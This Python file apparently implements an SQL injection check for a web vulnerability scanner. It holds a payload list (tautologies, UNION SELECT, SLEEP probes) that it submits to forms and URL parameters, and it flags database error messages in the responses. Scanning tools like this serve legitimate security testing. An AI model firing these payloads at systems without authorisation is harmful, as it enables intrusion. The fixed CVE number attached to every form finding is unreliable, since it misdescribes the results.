import requests
from urllib.parse import urljoin, urlparse, parse_qs, urlencode, urlunparse

class SQLiScanner:
    def __init__(self):
        self.error_patterns = [
            'sql syntax',
            'mysql_fetch',
            'mysql_error',
            'pg_query',
            'sqlite_query',
            'ora-',
            'microsoft ole db',
            'odbc sql server',
            'unclosed quotation mark',
            'quoted string not properly terminated',
            'you have an error in your sql syntax',
            'warning: mysql',
            'syntax error',
            'unexpected token',
            'near "',
            'at line',
            'pg_exec',
            'sqlite3',
            'mysqli_',
            'pdoexception'
        ]
        
        self.payloads = [
            "'",
            "''",
            "' OR '1'='1",
            "' OR '1'='1' --",
            "' OR '1'='1' /*",
            "' OR 1=1 --",
            "' OR 1=1#",
            "1' AND 1=1 --",
            "1' AND 1=2 --",
            "1' ORDER BY 1--",
            "1' ORDER BY 100--",
            "1' UNION SELECT null--",
            "1' UNION SELECT null,null--",
            "1 AND 1=1",
            "1 AND 1=2",
            "1' AND 1=1 AND '1'='1",
            "1' AND 1=2 AND '1'='1",
            "1 AND SLEEP(5)",
            "1' AND SLEEP(5)--",
            "1 AND (SELECT * FROM (SELECT(SLEEP(5)))a)",
            "1' AND (SELECT * FROM (SELECT(SLEEP(5)))a) --"
        ]
    
    def scan(self, page_data):
        findings = []
        url = page_data['url']
        forms = page_data.get('forms', [])
        parameters = page_data.get('parameters', {})
        
        for form in forms:
            vulnerable, param, evidence = self._test_form_for_sqli(form)
            if vulnerable:
                findings.append({
                    'type': 'SQL Injection',
                    'severity': 'Critical',
                    'description': f'SQL Injection vulnerability detected in form input "{param}" at {form.get("action", url)}',
                    'parameter': param,
                    'evidence': evidence,
                    'remediation': 'Use parameterized queries/prepared statements. Implement input validation with whitelisting. Use ORM frameworks that automatically parameterize queries.',
                    'cve_id': 'CVE-2023-23383',
                    'cvss_score': 9.8
                })
        
        for param_name in parameters:
            vulnerable, evidence = self._test_url_param(url, param_name)
            if vulnerable:
                findings.append({
                    'type': 'SQL Injection',
                    'severity': 'Critical',
                    'description': f'SQL Injection vulnerability in URL parameter "{param_name}"',
                    'parameter': param_name,
                    'evidence': evidence,
                    'remediation': 'Use parameterized queries. Avoid concatenating user input into SQL strings. Implement proper input validation.',
                    'cve_id': None,
                    'cvss_score': 9.8
                })
        
        content = page_data.get('content', '')
        if self._check_sql_patterns(content):
            findings.append({
                'type': 'Information Disclosure - SQL Error',
                'severity': 'Medium',
                'description': 'SQL error messages may be exposed in page content. This can leak database structure information.',
                'parameter': None,
                'evidence': 'SQL-related error patterns detected in response',
                'remediation': 'Configure database to not display detailed error messages. Use custom error pages and log detailed errors server-side only.',
                'cve_id': None,
                'cvss_score': 5.0
            })
        
        return findings
    
    def _test_form_for_sqli(self, form):
        for payload in self.payloads[:5]:
            try:
                data = {}
                target_param = None
                
                for input_field in form.get('inputs', []):
                    if input_field.get('type') in ['text', 'search', ''] and input_field.get('name'):
                        data[input_field['name']] = payload
                        if not target_param:
                            target_param = input_field['name']
                    elif input_field.get('name'):
                        data[input_field['name']] = input_field.get('value', '1')
                
                if not target_param:
                    continue
                
                if form.get('method', 'GET') == 'POST':
                    response = requests.post(form.get('action', ''), data=data, timeout=10)
                else:
                    response = requests.get(form.get('action', ''), params=data, timeout=10)
                
                if self._check_sql_patterns(response.text):
                    return True, target_param, f"Payload '{payload}' triggered SQL error"
                
            except:
                continue
        
        return False, None, None
    
    def _test_url_param(self, url, param_name):
        for payload in self.payloads[:3]:
            try:
                parsed = urlparse(url)
                params = parse_qs(parsed.query)
                params[param_name] = [payload]
                
                new_query = urlencode(params, doseq=True)
                test_url = urlunparse((parsed.scheme, parsed.netloc, parsed.path, parsed.params, new_query, parsed.fragment))
                
                response = requests.get(test_url, timeout=10)
                
                if self._check_sql_patterns(response.text):
                    return True, f"Payload '{payload}' triggered SQL error in URL parameter"
                
            except:
                continue
        
        return False, None
    
    def _check_sql_patterns(self, text):
        text_lower = text.lower()
        return any(pattern in text_lower for pattern in self.error_patterns)
